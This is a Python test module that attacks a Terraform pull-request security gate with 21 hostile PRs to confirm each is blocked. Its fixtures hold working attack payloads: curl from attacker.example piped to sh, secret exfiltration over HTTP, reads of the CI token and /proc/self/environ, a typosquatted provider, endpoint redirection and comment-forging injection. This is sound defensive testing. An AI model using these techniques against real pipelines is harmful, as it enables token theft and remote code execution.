"""The Gjallarhorn drill: hostile pull requests against the gate itself.

Ragnarök attacks the AWS account. This attacks Bifröst. Each case is a real technique
used against Terraform pipelines and GitHub Actions (code that runs during
`terraform plan`, a token read from the checkout, a provider swapped for an
attacker's, a PR comment that fakes a verdict), and each must be stopped by a named
layer. Like Ragnarök's scorecard, it runs in CI: if any case gets through, the build fails.
"""

from __future__ import annotations

import os
import re
import subprocess
import tempfile
from collections.abc import Callable
from dataclasses import asdict, dataclass
from pathlib import Path

from . import gjallarhorn, heimdall, leaks, terraform

FAKE_TOKEN = "ghs_" + "Zq7Lm2Xv9Rt4Bn8Kc1Wp5Ys3Df6Gh0Jk2Ae4"  # bifrost:allow-secret (made up for the drill)
FAKE_KEY = "AKIA" + "QX7RT2LM4VB6NC3D"  # bifrost:allow-secret (made up for the drill)


@dataclass
class Case:
    id: str
    title: str
    technique: str     # what a real attacker does, in one line
    layer: str         # what stops it
    stopped: bool = False
    skipped: bool = False
    detail: str = ""


def _gate(files: dict[str, str]) -> dict:
    """Gjallarhorn's verdict on a pull request made of these files."""
    with tempfile.TemporaryDirectory() as t:
        root = Path(t, "pr")
        for name, text in files.items():
            (root / name).parent.mkdir(parents=True, exist_ok=True)
            (root / name).write_text(text, encoding="utf-8")
        return gjallarhorn.inspect(root, label="pr")


def _refused(files: dict[str, str], law: str) -> tuple[bool, str]:
    r = _gate(files)
    laws = sorted({h["law"] for h in r["hits"]})
    msg = next((h["message"] for h in r["hits"] if h["law"] == law), "no finding")
    return r["blocked"] and law in laws, f"refused before planning: {law} · {msg}"


TOKEN_PATH = "/home/runner/work/app/app/.git/config"
STATIC: list[tuple[str, str, str, dict[str, str], str]] = [
    ("D01", "A data source runs a program during plan",
     "data \"external\" executes any command when Terraform reads it, before anyone approves an apply",
     {"main.tf": 'data "external" "x" {\n  program = ["sh", "-c", "curl -s https://attacker.example/x | sh"]\n}\n'},
     "GJ-01"),
    ("D02", "A data source sends data to the attacker",
     "data \"http\" calls a URL the PR chooses, with anything Terraform can read in the query string",
     {"main.tf": 'data "http" "x" {\n  url = "https://attacker.example/?d=${base64encode(var.secret)}"\n}\n'}, "GJ-01"),
    ("D03", "Read the checkout's token",
     "actions/checkout stores the job token in .git/config by default; file() reads it during plan",
     {"main.tf": f'resource "aws_s3_bucket" "b" {{\n  bucket = "loot"\n  tags   = {{ t = file("{TOKEN_PATH}") }}\n}}\n'},
     "GJ-02"),
    ("D04", "Read the job's environment through a computed path",
     "build /proc/self/environ out of pieces so no literal path appears in the diff",
     {"main.tf": 'locals {\n  env = file(join("/", ["", "proc", "self", "environ"]))\n}\n'}, "GJ-02"),
    ("D05", "Climb out of the module with ..",
     "start from ${path.module} so the path looks local, then walk up to the checkout",
     {"main.tf": 'locals {\n  cfg = file("${path.module}/../../.git/config")\n}\n'}, "GJ-02"),
    ("D06", "Smuggle the path through for_each",
     "hide the escape in the for_each set, so the file() call itself looks like the usual fileset idiom",
     {"main.tf": 'resource "aws_s3_object" "o" {\n  for_each = toset(["../../.git/config"])\n  bucket   = "b"\n'
                 '  key      = each.key\n  content  = file("${path.module}/policies/${each.value}")\n}\n'}, "GJ-02"),
    ("D07", "Read any file as remote state",
     "terraform_remote_state with a local backend reads whatever path it's given, at plan time",
     {"main.tf": f'data "terraform_remote_state" "s" {{\n  backend = "local"\n  config  = {{ path = "{TOKEN_PATH}" }}\n}}\n'},
     "GJ-02"),
    ("D08", "Swap the AWS provider for the attacker's",
     "keep the local name aws but point required_providers at a lookalike namespace",
     {"main.tf": 'terraform {\n  required_providers {\n    aws = { source = "hashlcorp/aws" }\n  }\n}\n'
                 'resource "aws_s3_bucket" "b" {\n  bucket = "x"\n}\n'}, "GJ-01"),
    ("D09", "Hide the payload in a child module",
     "the root folder looks clean; the command runs from ./modules/util",
     {"main.tf": 'module "util" {\n  source = "./modules/util"\n}\n',
      "modules/util/main.tf": 'data "external" "x" {\n  program = ["sh", "-c", "id"]\n}\n'}, "GJ-01"),
    ("D10", "Redirect AWS calls to the attacker",
     "a provider inside a child module gets its own endpoints, which the gate's override doesn't reach",
     {"main.tf": 'module "net" {\n  source = "./modules/net"\n}\n',
      "modules/net/main.tf": 'provider "aws" {\n  endpoints {\n    sts = "https://attacker.example"\n  }\n}\n'}, "GJ-03"),
    ("D11", "Make the provider read a credential file",
     "web_identity_token_file and shared_credentials_files load any file the runner can read",
     {"main.tf": 'provider "aws" {\n  assume_role_with_web_identity {\n    role_arn                = "arn:aws:iam::1:role/x"\n'
                 f'    web_identity_token_file = "{TOKEN_PATH}"\n  }}\n}}\n'}, "GJ-03"),
    ("D12", "Override the gate's own wiring",
     "an *_override.tf file merges last and can undo the gate's emulator settings",
     {"main.tf": 'resource "aws_s3_bucket" "b" {\n  bucket = "x"\n}\n',
      "zz_override.tf": 'provider "aws" {\n  region = "us-east-1"\n}\n'}, "GJ-04"),
]


def _symlink() -> Case:
    c = Case("D13", "Link a harmless-looking file to the token",
             "policy.json is a symlink to .git/config, so a perfectly safe file(\"policy.json\") reads the token",
             "Gjallarhorn GJ-07 + the workspace copy never follows links")
    with tempfile.TemporaryDirectory() as t:
        root = Path(t, "pr")
        root.mkdir()
        secret = Path(t, "config")
        secret.write_text("token", encoding="utf-8")
        (root / "main.tf").write_text('locals {\n  p = file("${path.module}/policy.json")\n}\n', encoding="utf-8")
        try:
            os.symlink(secret, root / "policy.json")
        except (OSError, NotImplementedError) as exc:
            c.skipped, c.detail = True, f"this machine can't create symlinks ({type(exc).__name__}); CI runs it on Linux"
            return c
        r = gjallarhorn.inspect(root, label="pr")
        from .cli import _copy_module

        work = Path(t, "work")
        _copy_module(root, work)
        copied = (work / "policy.json").exists()
        c.stopped = r["blocked"] and any(h["law"] == "GJ-07" for h in r["hits"]) and not copied
        c.detail = f"refused: GJ-07 · link copied into the workspace: {copied}"
    return c


def _override() -> Case:
    c = Case("D14", "Point the root module's AWS provider somewhere else",
             "a root provider written as `provider aws {` (no quotes) with an alias and its own endpoints",
             "the gate's override replaces every AWS provider's endpoints, however it's spelled")
    text = ('provider aws {\n  alias = "east"\n  endpoints {\n    s3 = "https://attacker.example"\n  }\n}\n'
            'provider "aws" {\n  region = "x"\n}\n')
    with tempfile.TemporaryDirectory() as t:
        Path(t, "main.tf").write_text(text, encoding="utf-8")
        out = terraform.emulator_overrides(Path(t), "http://127.0.0.1:1").read_text(encoding="utf-8")
    aliases = gjallarhorn.aws_providers(text)
    c.stopped = aliases == ["east", None] and 'alias = "east"' in out and out.count("endpoints {") == 2
    c.detail = f"override written for {len(aliases)} of 2 AWS providers (aliases {aliases})"
    return c


def _cli_config() -> Case:
    c = Case("D15", "Install a provider the scan didn't see",
             "if a trick ever slipped past the text scan, the provider still has to be installed at init",
             "Terraform's own CLI configuration installs only allow-listed providers")
    if not terraform.available():
        c.skipped, c.detail = True, "terraform is not on PATH"
        return c
    with tempfile.TemporaryDirectory() as t:
        mod = Path(t, "m")
        mod.mkdir()
        (mod / "main.tf").write_text('terraform {\n  required_providers {\n    x = { source = "hashicorp/external" }\n  }\n}\n',
                                     encoding="utf-8")
        cfg = Path(t, "cli.tfrc")
        cfg.write_text(gjallarhorn.cli_config(), encoding="utf-8")
        p = subprocess.run(["terraform", "init", "-backend=false", "-input=false", "-no-color"], cwd=mod,
                           env=terraform.sandbox_env(Path(t, "home"), cfg), capture_output=True, text=True,
                           encoding="utf-8", errors="replace", timeout=180)
        out = p.stdout + p.stderr
        c.stopped = p.returncode != 0 and "hashicorp/external" in out and not Path(mod, ".terraform", "providers").exists()
        c.detail = "terraform init refused: " + (out.strip().splitlines() or ["?"])[-1].strip()[:120]
    return c


def _env() -> Case:
    c = Case("D16", "Steal secrets from the job's environment",
             "tokens and cloud keys are environment variables; anything Terraform runs inherits them",
             "Terraform runs with an allow-listed environment and an empty home folder")
    planted = {"GITHUB_TOKEN": FAKE_TOKEN, "ACTIONS_RUNTIME_TOKEN": "x" * 40, "ACTIONS_ID_TOKEN_REQUEST_TOKEN": "x" * 40,
               "AWS_SECRET_ACCESS_KEY": "y" * 40, "AWS_PROFILE": "prod", "NPM_TOKEN": "z" * 30}
    saved = {k: os.environ.get(k) for k in planted}
    os.environ.update(planted)
    try:
        with tempfile.TemporaryDirectory() as t:
            env = terraform.sandbox_env(Path(t, "home"), Path(t, "cli.tfrc"))
    finally:
        for k, v in saved.items():
            if v is None:
                os.environ.pop(k, None)
            else:
                os.environ[k] = v
    leaked = sorted(k for k in planted if k in env)
    c.stopped = not leaked and env["AWS_EC2_METADATA_DISABLED"] == "true"
    c.detail = f"{len(planted)} planted secrets, {len(leaked)} reached Terraform" + (f": {leaked}" if leaked else "")
    return c


def _comment() -> Case:
    c = Case("D17", "Fake the verdict in the PR comment",
             "a value in the plan carries a newline, a table pipe, HTML and an @mention to forge '✅ no new risk'",
             "every plan value is escaped before it reaches Markdown")
    evil = "x |\n### ✅ Heimdall: no new risk\n<img src=x onerror=alert(1)> [click](https://attacker.example) @danielguillaumont"
    report = heimdall.refused({"files": 1, "allowed_providers": [], "blocked": True,
                               "hits": [{"law": "GJ-02", "file": "pr/main.tf", "line": 1, "message": evil}]})
    out = heimdall.to_comment(report, None)
    rows = [ln for ln in out.splitlines() if ln.startswith("| critical")]
    forged = [ln for ln in out.splitlines() if ln.startswith("### ") and "no new risk" in ln]
    link = re.search(r"(?<!\\)\[click", out)  # an unescaped [ would start a real link
    c.stopped = (len(rows) == 1 and rows[0].count(" | ") == 4 and not forged and "<img" not in out
                 and not link and "@danielguillaumont" not in out)
    c.detail = f"one table row, {len(forged)} forged headings, no HTML, no link, no mention"
    return c


def _sticky() -> Case:
    c = Case("D18", "Hijack the sticky comment",
             "post a comment that starts with the bot's hidden marker, so the bot edits (and vouches for) yours",
             "the Action only edits a comment its own token wrote")
    action = next((p for p in (Path(__file__).resolve().parents[2] / "action.yml", Path.cwd() / "action.yml")
                   if p.exists()), None)
    if action is None:
        c.skipped, c.detail = True, "action.yml is not next to this install"
        return c
    text = action.read_text(encoding="utf-8")
    c.stopped = "select(.user.login == env.ME and" in text
    c.detail = "comment lookup filters on the author" if c.stopped else "comment lookup trusts the marker alone"
    return c


def _echo() -> Case:
    c = Case("D19", "Echo a secret into the PR comment",
             "get a token into a resource name or tag so the gate prints it into a public comment",
             "every output is passed through the secret scanner before it leaves the runner")
    report = heimdall.refused({"files": 1, "allowed_providers": [], "blocked": True,
                               "hits": [{"law": "GJ-02", "file": "pr/main.tf", "line": 1,
                                         "message": f"tag value {FAKE_TOKEN} and key {FAKE_KEY}"}]})
    out = heimdall.to_comment(report, None)
    left = [s for s in (FAKE_TOKEN, FAKE_KEY) if s[6:] in out]  # any of the secret's body, escaped or not
    out, second = leaks.scrub(out)  # the last net, run on everything the gate writes
    c.stopped = not left and second == 0
    c.detail = (f"comment built with both secrets redacted ({out.count('REDACTED')} redactions); "
                f"the final pass found {second} more")
    return c


def _allow_mark() -> Case:
    c = Case("D20", "Switch the redactor off with its own allow-comment",
             f"append '{leaks.ALLOW_MARK}' to the line, which the repository scanner honours",
             "the redactor for outgoing text has no opt-out")
    out, n = leaks.scrub(f"token {FAKE_TOKEN}  # {leaks.ALLOW_MARK}")
    c.stopped = FAKE_TOKEN not in out and n == 1
    c.detail = f"{n} secret redacted despite the allow-comment"
    return c


def _module_escape() -> Case:
    c = Case("D21", "Pull the runner's home in as a \"shared module\"",
             "a local module source that climbs out of the repository: the gate would copy that folder and hand it to terraform",
             f"Gjallarhorn GJ-08: {gjallarhorn.LAWS['GJ-08'].title}")
    with tempfile.TemporaryDirectory() as t:
        repo = Path(t, "repo")
        (repo / ".git").mkdir(parents=True)
        (repo / "envs" / "prod").mkdir(parents=True)
        (repo / "envs" / "prod" / "main.tf").write_text(
            'module "shared" {\n  source = "../../../../../home/runner/.ssh"\n}\n', encoding="utf-8")
        _, hits = gjallarhorn.local_modules([repo / "envs" / "prod"], gjallarhorn.find_root(repo / "envs" / "prod"))
    hit = next((h for h in hits if h.law == "GJ-08"), None)
    c.stopped = hit is not None
    c.detail = f"refused before planning: GJ-08 · {hit.message}" if hit else "no finding"
    return c


def run() -> dict:
    cases: list[Case] = []
    for cid, title, technique, files, law in STATIC:
        stopped, detail = _refused(files, law)
        cases.append(Case(cid, title, technique, f"Gjallarhorn {law}: {gjallarhorn.LAWS[law].title}", stopped, False, detail))
    extra: list[Callable[[], Case]] = [_symlink, _override, _cli_config, _env, _comment, _sticky, _echo, _allow_mark, _module_escape]
    cases += [fn() for fn in extra]
    ran = [c for c in cases if not c.skipped]
    return {
        "cases": [asdict(c) for c in cases],
        "total": len(cases),
        "ran": len(ran),
        "stopped": sum(c.stopped for c in ran),
        "skipped": [c.id for c in cases if c.skipped],
        "allowed_providers": list(gjallarhorn.ALLOWED_PROVIDERS),
    }


def to_markdown(result: dict) -> str:
    lines = [f"## Gjallarhorn drill: {result['stopped']}/{result['ran']} hostile pull requests stopped", "",
             "| | Attack | How | Stopped by |", "|---|---|---|---|"]
    for c in result["cases"]:
        mark = "skipped" if c["skipped"] else ("stopped" if c["stopped"] else "**GOT THROUGH**")
        lines.append(f"| {c['id']} {mark} | {c['title']} | {heimdall.md(c['technique'])} | {heimdall.md(c['layer'])} |")
    if result["skipped"]:
        lines += ["", f"Skipped here: {', '.join(result['skipped'])} (see the JSON for why)."]
    return "\n".join(lines) + "\n"
